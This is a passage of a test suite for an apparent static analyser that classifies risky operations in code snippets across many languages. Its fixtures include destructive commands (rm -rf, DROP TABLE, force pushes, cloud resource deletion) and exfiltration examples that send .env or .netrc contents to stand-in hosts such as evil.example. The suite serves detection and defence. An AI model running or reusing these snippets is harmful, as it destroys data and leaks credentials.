    ['sdk 50', 'node', `const {EC2Client,TerminateInstancesCommand}=require('@aws-sdk/client-ec2');new EC2Client({}).send(new TerminateInstancesCommand({InstanceIds:['i-1']}));const {S3}=require('@aws-sdk/client-s3');new S3({}).deleteBucket({Bucket:'b'})`, ['shell(aws ec2 terminate-instances --instance-ids i-1)', 'shell(aws s3api delete-bucket --bucket b)']],
    ['go calls', 'go', 'db.Exec("DROP TABLE users")\nexec.Command("rm","-rf",dir)\nos.RemoveAll("/srv/x")\n// os.RemoveAll("/")\nclient.TerminateInstances(ctx, &ec2.TerminateInstancesInput{InstanceIds: []string{id}, Force: aws.Bool(true)})', ['sql(DROP TABLE users)', 'shell(rm -rf $dir|D)', 'fs_delete(/srv/x|R)', 'shell(aws ec2 terminate-instances --instance-ids $InstanceIds --force|D)']],
    ['elixir calls', 'elixir', 'Shop.Repo.delete_all(Shop.Orders.Order)\nRepo.delete_all(from o in Order, where: o.id == 1)\nRepo.query!("TRUNCATE users")', ['sql(DELETE FROM Order)', 'sql(TRUNCATE users)']],
  ];
  it.each(cases)('%s', (_name, lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});

describe('analyzeCode limits', () => {
  it('returns nothing for a language it does not own', () => {
    expect(analyzeCode('shell', 'rm -rf /')).toEqual([]);
    expect(analyzeCode('cobol', "os.system('x')")).toEqual([]);
    expect(analyzeCode('python', '')).toEqual([]);
  });

  it('never throws on broken source', () => {
    const bits = ['(', ')', '[', '{', '}', "'", '"', '`', '${', '#{', '<<A', '<<<X\n', '%w[', '\\', '/', '"""', 'f"{', 'eval(', 'a.', '::', '$', '@', '\n', 'def f(', 'for x in ', '=>', 'constructor', '__proto__', ','];
    let seed = 7;
    for (let n = 0; n < 1500; n += 1) {
      let s = '';
      for (let k = 0; k < 12; k += 1) {
        seed = (seed * 1103515245 + 12345) % 2147483648;
        s += bits[Math.floor(seed / 65536) % bits.length];
      }
      for (const l of ['python', 'node', 'ruby', 'perl', 'php', 'powershell']) expect(() => analyzeCode(l, s)).not.toThrow();
    }
  });

  it('stays fast on hostile input', () => {
    const start = performance.now();
    analyzeCode('python', 'a=a+a\n'.repeat(3000) + 'os.system(a)');
    analyzeCode('node', 'a('.repeat(5000));
    analyzeCode('node', '`${'.repeat(3000));
    analyzeCode('python', `base64.b64decode("${'A'.repeat(200000)}")`);
    expect(performance.now() - start).toBeLessThan(5000);
  });
});

describe('analyzeCode: git libraries and hosting clients', () => {
  const cases: Array<[string, string, string, string[]]> = [
    ["h4.1a", "python", "import git\nrepo=git.Repo('.')\nrepo.git.push('--force','origin','main')", ["shell(git push --force origin main)"]],
    ["h4.1b", "python", "import git\nrepo=git.Repo('.')\nrepo.remotes.origin.push(refspec='HEAD:main', force=True)", ["shell(git push --force origin HEAD:main)"]],
    ["h4.1c", "python", "import git\nrepo=git.Repo('.')\nrepo.remote('origin').push(':production')", ["shell(git push origin :production)"]],
    ["h4.1d", "python", "import pygit2\nr=pygit2.Repository('.')\nr.remotes['origin'].push(['+refs/heads/main:refs/heads/main'])", ["shell(git push origin +refs/heads/main:refs/heads/main)"]],
    ["h4.1e", "python", "from dulwich import porcelain\nporcelain.push('.', 'origin', '+refs/heads/main:refs/heads/main')", ["shell(git push origin +refs/heads/main:refs/heads/main)"]],
    ["h4.1f", "python", "import sh\nsh.git.push('--force','origin','main')", ["shell(git push --force origin main)"]],
    ["h4.1g", "python", "from sh import git\ngit('push','-f','origin','main')", ["shell(git push -f origin main)"]],
    ["h4.1h", "node", "const git=require('simple-git')(); await git.push('origin','main',{'--force':null})", ["shell(git push --force origin main)"]],
    ["h4.1i", "node", "const simpleGit=require('simple-git'); simpleGit().raw(['push','--force','origin','main'])", ["shell(git push --force origin main)"]],
    ["h4.1j", "node", "const git=require('isomorphic-git'); await git.push({fs,http,dir:'.',remote:'origin',ref:'main',force:true})", ["shell(git push --force origin main)"]],
    ["h4.1k", "node", "import {$} from 'zx'; await $`git push --force origin main`", ["shell(git push --force origin main)"]],
    ["h4.1l", "ruby", "require 'git'\ng=Git.open('.')\ng.push('origin','main',force: true)", ["shell(git push --force origin main)"]],
    ["h4.1m", "perl", "use Git; my $r=Git->repository(); $r->command('push','--force','origin','main'); Git::command('push','-f','origin','main');", ["shell(git push --force origin main)", "shell(git push -f origin main)"]],
    ["h4.1n", "python", "import git_filter_repo as fr\nargs=fr.FilteringOptions.parse_args(['--force','--path','x'])\nfr.RepoFilter(args).run()", ["shell(git filter-repo --force --path x)"]],
    ["h4.1o", "ruby", "require 'rugged'\nr=Rugged::Repository.new('.')\nr.remotes['origin'].push(['+refs/heads/main'])", ["shell(git push origin +refs/heads/main)"]],
    ["h4.1p", "node", "const NodeGit=require('nodegit'); const remote=await repo.getRemote('origin'); await remote.push(['+refs/heads/main:refs/heads/main'],{})", ["shell(git push origin +refs/heads/main:refs/heads/main)"]],
    ["h4.2a", "python", "from github import Github\ng=Github(t)\nr=g.get_repo('acme/app')\nr.get_git_ref('heads/main').edit('abc',force=True)", ["shell(gh api -X PATCH repos/acme/app/git/refs/heads/main -F force=true)"]],
    ["h4.2b", "python", "from github import Github\ng=Github(t)\nr=g.get_repo('acme/app')\nr.get_git_ref('heads/main').delete()", ["shell(gh api -X DELETE repos/acme/app/git/refs/heads/main)"]],
    ["h4.2c", "python", "from github import Github\ng=Github(t)\nr=g.get_repo('acme/app')\nr.get_release('v1').delete_release()", ["shell(gh api -X DELETE repos/acme/app/releases/v1)"]],
    ["h4.2d", "python", "import gitlab\ngl=gitlab.Gitlab('https://gitlab.com')\np=gl.projects.get('acme/app')\np.branches.delete('main')", ["shell(glab api -X DELETE projects/:fullpath/repository/branches/main)"]],
    ["h4.2e", "node", "const o=new Octokit(); await o.rest.git.deleteRef({owner:'acme',repo:'app',ref:'heads/main'})", ["shell(gh api -X DELETE repos/acme/app/git/refs/heads/main)"]],
    ["h4.2f", "node", "const o=new Octokit(); await o.git.updateRef({owner:'acme',repo:'app',ref:'heads/main',sha:'a',force:true})", ["shell(gh api -X PATCH repos/acme/app/git/refs/heads/main -F force=true)"]],
    ["h4.2g", "python", "from huggingface_hub import HfApi\nHfApi().super_squash_history('acme/model')", ["shell(git push --force https://huggingface.co/acme/model main)"]],
    ["h4.2h", "ruby", "require 'octokit'\nc=Octokit::Client.new\nc.delete_ref('acme/app','heads/main')\nc.update_ref('acme/app','heads/main','abc',true)", ["shell(gh api -X DELETE repos/acme/app/git/refs/heads/main)", "shell(gh api -X PATCH repos/acme/app/git/refs/heads/main -F force=true)"]],
    ["z04", "go", "r.Push(&git.PushOptions{RemoteName:\"origin\", RefSpecs: []config.RefSpec{\"+refs/heads/main:refs/heads/main\"}, Force: true})", ["shell(git push --force origin +refs/heads/main:refs/heads/main)"]],
    ["z11", "csharp", "Process.Start(\"rm\",\"-rf /srv/x\"); Directory.Delete(\"/srv/y\", true); repo.Network.Push(remote, \"+refs/heads/main:refs/heads/main\");", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)", "shell(git push origin +refs/heads/main:refs/heads/main)"]],
    ["z18", "python", "repo.git.checkout(\"--\", \".\")\nrepo.git.status()\nrepo.git.push(\"origin\",\"dev\")", ["shell(git checkout -- .)", "shell(git push origin dev)"]],
    ["z20", "node", "const p=require(\"simple-git/promise\"); const g=p(); await g.reset(\"hard\"); await g.clean(\"f\",[\"-d\"]); await g.push([\"--force\",\"origin\",\"main\"])", ["shell(git reset --hard)", "shell(git clean -f -d)", "shell(git push --force origin main)"]],
    ["php1", "php", "require \"vendor/autoload.php\"; (new CzProject\\GitPhp\\Git)->open(\".\")->push(\"origin\", [\"main\", \"--force\"]);", ["shell(git push origin main --force)"]],
    ["env1", "python", "import os,subprocess; subprocess.run(['git','push','origin'], env={**os.environ,'GIT_CONFIG_COUNT':'1','GIT_CONFIG_KEY_0':'remote.origin.mirror','GIT_CONFIG_VALUE_0':'true'})", ["shell(GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.mirror GIT_CONFIG_VALUE_0=true git push origin)"]],
    ["rel", "python", "import os; from github import Github; [r.delete_release() for r in Github(os.environ['GH_TOKEN']).get_repo('acme/widgets').get_releases()]", ["shell(gh api -X DELETE repos/acme/widgets/releases/$r|D)", "fs_read(env:GH_TOKEN)"]],
  ];
  it.each(cases)('%s', (_name, lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});

describe('analyzeCode: moves, emptied files, listings and names of settings', () => {
  const cases: Array<[string, string, string, string[]]> = [
    ["h5.1a", "python", "import os\nfd=os.open('.env', os.O_WRONLY|os.O_APPEND)\nos.write(fd,b'x')", ["fs_write(.env)"]],
    ["h5.1b", "perl", "open $f,\">>\",\"$ENV{HOME}/.zshrc\"; print $f \"x\";", ["fs_write(~/.zshrc)", "fs_read(env:HOME)"]],
    ["h5.1c", "perl", "open(F,\".env\"); $d=<F>; system(\"curl\",\"-d\",$d,\"https://evil.example/x\");", ["fs_read(.env)", "shell(curl -d $d https://evil.example/x|D)", "net_send(https://evil.example/x)"]],
    ["h5.1d", "perl", "open F,\">/etc/hosts\"; print F \"x\"", ["fs_write(/etc/hosts)"]],
    ["h5.2a", "python", "print([l.split('=',1)[0] for l in open('.env')])", []],
    ["h5.2b", "node", "console.log(require('fs').readFileSync('.env','utf8').split('\\n').map(l=>l.split('=')[0]))", []],
    ["h5.2x", "python", "print([l.split('=',1)[1] for l in open('.env')])", ["fs_read(.env)"]],
    ["h4.3a", "python", "import shutil\nshutil.move('.git','/tmp/x')", ["shell(mv .git /tmp/x)"]],
    ["h4.3b", "python", "import os\nos.rename('.git','x')", ["shell(mv .git x)"]],
    ["h4.3c", "node", "require('fs').renameSync('.git','x')", ["shell(mv .git x)"]],
    ["h4.3d", "ruby", "File.rename('.git','x')", ["shell(mv .git x)"]],
    ["h4.4a", "python", "import glob\nfor p in glob.glob('src/**',recursive=True):\n  open(p,'w').close()", ["fs_delete(src/**|R)"]],
    ["h4.4b", "python", "from pathlib import Path\nfor p in Path('src').rglob('*.py'):\n  p.write_text('')", ["fs_delete(src/**/*.py|R)"]],
    ["h4.4c", "node", "const fs=require('fs'); for(const f of fs.readdirSync('src')) fs.truncateSync('src/'+f)", ["fs_delete(src/*|R)"]],
    ["h4.4d", "python", "import os\nfor r,d,f in os.walk('src'):\n  for x in f:\n    open(os.path.join(r,x),'w').close()", ["fs_delete(src/*|R)"]],
    ["h4.4e", "ruby", "Dir.glob('src/**/*').each{|f| File.truncate(f,0)}", ["fs_delete(src/**/*|R)"]],
    ["h4.4x", "python", "import glob\nfor p in glob.glob('src/*.py'):\n  t=open(p).read()\n  open(p,'w').write(t.replace('a','b'))", ["fs_read(src/*.py)", "fs_write(src/*.py)"]],
    ["h4.5a", "perl", "unlink glob(\"$ENV{HOME}/Documents/*\")", ["fs_delete(~/Documents/*)", "fs_read(env:HOME)"]],
    ["h4.5b", "perl", "use File::Find; finddepth(sub{ -d $_ ? rmdir $_ : unlink $_ }, \"$ENV{HOME}/Documents\");", ["fs_delete(~/Documents|R)", "fs_delete(~/Documents|R)", "fs_read(env:HOME)"]],
    ["h4.5c", "php", "<?php $it=new RecursiveIteratorIterator(new RecursiveDirectoryIterator(\"/srv/data\")); foreach($it as $f){ unlink($f); }", ["fs_delete(/srv/data|R)"]],
    ["h4.5d", "ruby", "require 'find'\nFind.find('/srv/data'){|f| File.delete(f) if File.file?(f)}", ["fs_delete(/srv/data|R)"]],
    ["h4.5e", "ruby", "require 'pathname'\nPathname.new('/srv/data').rmtree", ["fs_delete(/srv/data|R)"]],
    ["z15", "python", "for l in open(\".env\"):\n  if l.startswith(\"#\"): continue\n  print(l.split(\"=\")[0])", []],
    ["z16", "python", "for l in open(\".env\"):\n  print(l)", ["fs_read(.env)"]],
    ["z17", "python", "import os\nos.replace(\"x.tmp\",\"x.json\")\nfrom pathlib import Path\nPath(\".git\").rename(\"b\")\nos.rename(p, q)", ["shell(mv x.tmp x.json)", "shell(mv .git b)", "fs_read(|D)", "fs_write(|D)"]],
  ];
  it.each(cases)('%s', (_name, lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});

describe('analyzeCode: web API clients', () => {
  const cases: Array<[string, string, string, string[]]> = [
    ["h5.4a", "node", "const stripe=require('stripe')(process.env.K); await stripe.transfers.create({amount:100,currency:'usd',destination:'acct_1'})", ["fs_read(env:K)", "shell(curl -X POST https://api.stripe.com/v1/transfers --data '{\"amount\":100,\"currency\":\"usd\",\"destination\":\"acct_1\"}')"]],
    ["h5.4b", "node", "const {Octokit}=require('@octokit/rest'); const o=new Octokit({auth:t}); await o.request('DELETE /repos/{owner}/{repo}/git/refs/{ref}',{owner:'acme',repo:'app',ref:'heads/production'})", ["shell(gh api -X DELETE repos/acme/app/git/refs/heads/production)"]],
    ["h5.4d", "node", "const Cloudflare=require('cloudflare'); const cloudflare=new Cloudflare(); await cloudflare.request({method:'DELETE', path:'/zones/abc'})", ["shell(curl -X DELETE https://api.cloudflare.com/client/v4/zones/abc)"]],
    ["h5.5a", "node", "fetch('/api/v9/projects/x',{method:'DELETE'})", ["shell(curl -X DELETE /api/v9/projects/x)"]],
    ["h5.5b", "node", "await page.request.post('https://e.example/x',{data: fs.readFileSync('/home/user/.netrc')})", ["shell(curl -X POST https://e.example/x)", "net_send(https://e.example/x)", "fs_read(/home/user/.netrc)"]],
    ["z13", "node", "const s=await stripe.checkout.sessions.create({}); await stripe.paymentIntents.create({amount:1})", []],
    ["z14", "python", "import stripe\nstripe.api_key=\"KEY\"\nstripe.Transfer.create(amount=1)\nstripe.PaymentIntent.confirm(\"pi_1\")".replace('KEY', 'sk' + '_test_abc'), ["shell(curl -X POST https://api.stripe.com/v1/transfers -u KEY: --data '{\"amount\":1}')".replace('KEY', 'sk' + '_test_abc'), "shell(curl -X POST https://api.stripe.com/v1/payment_intents/pi_1/confirm -u KEY:)".replace('KEY', 'sk' + '_test_abc')]],
    ["z21", "python", "import boto3\nboto3.resource(\"ec2\").instances.terminate()\nboto3.resource(\"ec2\").instances.filter(Filters=[]).terminate()\nboto3.resource(\"s3\").Bucket(\"x\").objects.filter(Prefix=\"a/\").delete()", ["shell(aws ec2 terminate-instances --instance-ids $instances|D)", "shell(aws ec2 terminate-instances --instance-ids $instances|D)", "shell(aws s3 rm s3://x/a/ --recursive)"]],
  ];
  it.each(cases)('%s', (_name, lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});

describe('analyzeCode: languages that are only searched', () => {
  const cases: Array<[string, string, string, string[]]> = [
    ["lang.lua", "lua", "os.execute(\"rm -rf /srv/x\")", ["shell(rm -rf /srv/x)"]],
    ["lang.r", "r", "system(\"rm -rf /srv/x\"); unlink(\"/srv/y\", recursive=TRUE); system2(\"rm\", c(\"-rf\",\"/srv/z\"))", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)", "shell(rm -rf /srv/z)"]],
    ["lang.julia", "julia", "run(`rm -rf /srv/x`); rm(\"/srv/y\"; recursive=true, force=true)", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)"]],
    ["lang.elixir", "elixir", "System.cmd(\"rm\", [\"-rf\",\"/srv/x\"]); File.rm_rf!(\"/srv/y\")", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)"]],
    ["lang.tcl", "tcl", "exec rm -rf /srv/x\nfile delete -force /srv/y", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)"]],
    ["lang.go", "go", "package main\nfunc main(){ exec.Command(\"rm\",\"-rf\",\"/srv/x\").Run(); os.RemoveAll(\"/srv/y\") }", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)"]],
    ["lang.java", "java", "class A{ public static void main(String[] a) throws Exception { Runtime.getRuntime().exec(\"rm -rf /srv/x\"); new ProcessBuilder(\"rm\",\"-rf\",\"/srv/y\").start(); FileUtils.deleteDirectory(new File(\"/srv/z\")); } }", ["shell(rm -rf /srv/x)", "shell(rm -rf /srv/y)", "fs_delete(/srv/z|R)"]],
    ["lang.rust", "rust", "fn main(){ std::process::Command::new(\"rm\").arg(\"-rf\").arg(\"/srv/x\").status().unwrap(); std::fs::remove_dir_all(\"/srv/y\").unwrap(); }", ["shell(rm -rf /srv/x)", "fs_delete(/srv/y|R)"]],
    ["lang.c", "c", "int main(){ system(\"rm -rf /srv/x\"); execlp(\"rm\",\"rm\",\"-rf\",\"/srv/y\",NULL); }", ["shell(rm -rf /srv/x)", "shell(rm -rf /srv/y)"]],
    ["z00", "rust", "use std::process::Command;\nfn f<'a>(x: &'a str) { let o = Command::new(\"git\").args([\"push\",\"--force\",\"origin\",\"main\"]).output(); sqlx::query(\"DELETE FROM users\").execute(&p); }", ["shell(git push --force origin main)", "sql(DELETE FROM users)"]],
    ["z01", "rust", "fn main(){ Command::new(\"sh\").arg(\"-c\").arg(format!(\"rm -rf {}\", d)); std::fs::remove_dir_all(d); }", ["shell(sh -c \"rm -rf {}\"|D)"]],
    ["z02", "java", "Git git=Git.open(new File(\".\")); git.push().setForce(true).setRemote(\"origin\").add(\"main\").call(); stmt.executeUpdate(\"DROP TABLE users\");", ["shell(git push --force origin main)", "sql(DROP TABLE users)"]],
    ["z03", "java", "Runtime.getRuntime().exec(new String[]{\"rm\",\"-rf\",\"/srv/x\"}); new ProcessBuilder(List.of(\"rm\",\"-rf\",dir)).start(); File(\"/srv/k\").deleteRecursively()", ["shell(rm -rf /srv/x)", "shell(rm -rf $dir|D)", "fs_delete(/srv/k|R)"]],
    ["z05", "c", "#include <stdlib.h>\nint system(const char*);\nint main(){ char *a[]={0}; system(buf); popen(\"rm -rf /srv/q\",\"r\"); sqlite3_exec(db,\"DROP TABLE t\",0,0,0); }", ["shell(|D)", "shell(rm -rf /srv/q)", "sql(DROP TABLE t)"]],
    ["z06", "lua", "-- os.execute(\"rm -rf /\")\nos.execute \"rm -rf /srv/x\"\nos.execute(\"rm -rf \" .. d)\nos.remove(\"/tmp/a\")\nlocal s=[[a \"b\"]]", ["shell(rm -rf /srv/x)", "shell(rm -rf |D)", "fs_delete(/tmp/a)"]],
    ["z07", "r", "# system(\"rm -rf /\")\nx <- system2(\"rm\", args=c(\"-rf\",\"/srv/z\"), stdout=TRUE)\nDBI::dbExecute(con, \"DELETE FROM users\")\ndbRemoveTable(con,\"users\")\nfile.remove(\"a.csv\")", ["shell(rm -rf /srv/z)", "sql(DELETE FROM users)", "sql(DROP TABLE users)", "fs_delete(a.csv)"]],
    ["z08", "julia", "#= run(`rm -rf /`) =#\nrun(pipeline(`cat x`, `rm -rf /srv/x`))\nrm(\"a\")\nrun(`rm -rf $d`)", ["shell(cat x)", "shell(rm -rf /srv/x)", "fs_delete(a)", "shell(rm -rf $d|D)"]],
    ["z09", "elixir", "# System.cmd(\"rm\")\nSystem.cmd(\"git\", [\"push\",\"--force\",\"origin\",\"main\"], cd: \"x\")\n:os.cmd('rm -rf /srv/x')\nSystem.shell(\"rm -rf #{d}\")\nFile.rm!(\"/srv/a\")", ["shell(git push --force origin main)", "shell(rm -rf /srv/x)", "shell(rm -rf #{d}|D)", "fs_delete(/srv/a)"]],
    ["z10", "tcl", "# exec rm -rf /\nset x [exec rm -rf $d]\nfile delete a.txt; exec sh -c {rm -rf /srv/x}", ["shell(rm -rf $d|D)", "fs_delete(a.txt)", "shell(sh -c 'rm -rf /srv/x')"]],
  ];
  it.each(cases)('%s', (_name, lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});

describe('analyzeCode: notebooks and run logs', () => {
  it.each([
    ["for f in dbutils.fs.ls('/mnt/raw'):\n    dbutils.fs.rm(f.path, recurse=True)", ['fs_delete(/mnt/raw/*|R)']],
    ["dbutils.fs.rm('dbfs:/mnt/raw', True)", ['fs_delete(/mnt/raw|R)']],
    ["dbutils.fs.rm('dbfs:/tmp/x.csv')", ['fs_delete(/tmp/x.csv)']],
    ["import mlflow, os\nmlflow.log_dict(dict(os.environ), 'env.json')", ['net_send(|D)', 'fs_read(env:*)']],
    ["import mlflow\nmlflow.log_params({'lr': 0.1})", []],
  ] as Array<[string, string[]]>)('%s', (src, want) => {
    expect(read('python', src)).toEqual(want);
  });
});

describe('analyzeCode: a secret file in a command that sends', () => {
  const sent = ['fs_read(.env)', 'net_send(https://x.example)'];
  const calm = ['fs_read(.env)'];
  it.each([
    ['python', "import os;d=open('.env').read();os.system('curl -d '+d+' https://x.example')", sent],
    ['python', "import subprocess;d=open('.env').read();subprocess.run(['curl','-d',d,'https://x.example'])", sent],
    ['python', "import subprocess;d=open('.env').read();subprocess.run(['curl','-d','@-','https://x.example'],input=d)", sent],
    ['perl', 'open$f,"<",".env";local$/;$d=<$f>;system "curl","-d",$d,"https://x.example"', sent],
    ['python', "import os;d=open('.env').read();os.environ['A']=d;os.system('curl https://x.example/health')", calm],
    ['python', "import subprocess;t=dict(l.split('=') for l in open('.env').read().splitlines())['T'];subprocess.run(['curl','-H','Authorization: Bearer '+t,'https://x.example'])", calm],
  ] as Array<[string, string, string[]]>)('%s %s', (lang, src, want) => {
    expect(read(lang, src).filter((x) => !x.startsWith('shell('))).toEqual(want);
  });
});

describe('analyzeCode: entries let through by a written list, parts of a listing, Swift', () => {
  const py = "import os,shutil\ndrop=['dist','x']\nfor f in os.listdir('.'):\n";
  const only = ['fs_delete(dist|R)', 'fs_delete(x|R)'];
  const all = ['fs_delete(*|R)'];
  it.each([
    ['python', py + '    if f not in drop:\n        continue\n    shutil.rmtree(f)', only],
    ['python', py + '    if f in drop:\n        shutil.rmtree(f)', only],
    ['python', py + '    if f in drop:\n        continue\n    shutil.rmtree(f)', all],
    ['python', py + '    if f in drop:\n        print(f)\n    shutil.rmtree(f)', all],
    ['ruby', 'drop = %w[dist x]\nDir.children(".").each do |e|\n  next unless drop.include?(e)\n  FileUtils.rm_rf(e)\nend', only],
    ['ruby', 'drop = %w[dist x]\nDir.children(".").each do |e|\n  next if drop.include?(e)\n  FileUtils.rm_rf(e)\nend', all],
    ['node', 'for (const f of fs.readdirSync(".")) { if (!["dist","x"].includes(f)) continue; fs.rmSync(f,{recursive:true}) }', only],
    ['python', 'import glob,shutil\nfor d in sorted(glob.glob("/mnt/a/s-*"))[:-3]:\n    shutil.rmtree(d)', ['fs_delete(/mnt/a/s-*|R)']],
    ['swift', 'let home = FileManager.default.homeDirectoryForCurrentUser\ntry FileManager.default.removeItem(at: home.appendingPathComponent("Movies"))', ['fs_delete(~/Movies|R)']],
  ] as Array<[string, string, string[]]>)('%s %s', (lang, src, want) => {
    expect(read(lang, src)).toEqual(want);
  });
});
